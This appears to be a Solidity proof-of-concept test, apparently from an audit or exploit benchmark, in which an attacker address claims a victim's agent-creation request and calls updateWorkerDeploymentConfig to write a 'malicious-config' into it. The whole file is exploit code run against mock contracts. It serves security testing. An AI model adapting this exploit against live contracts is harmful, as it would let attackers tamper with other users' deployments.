// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.20 <0.9.0;

import "./ExhibitHarness.sol";

contract Exploit_213_L08_r3 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);
    bytes32 internal proj;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest() private returns (bytes32 requestID) {
        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            proj,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim();

        proj = keccak256("victim-project");
        bytes32 requestID = _createRequest();

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(proj, requestID);

        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken),
            proj,
            requestID,
            "malicious-config"
        );

        vm.prank(ATTACKER);
        (bool ok,) = address(blueprint).call(data);
        assertTrue(ok, "worker cannot poison config");
    }
}
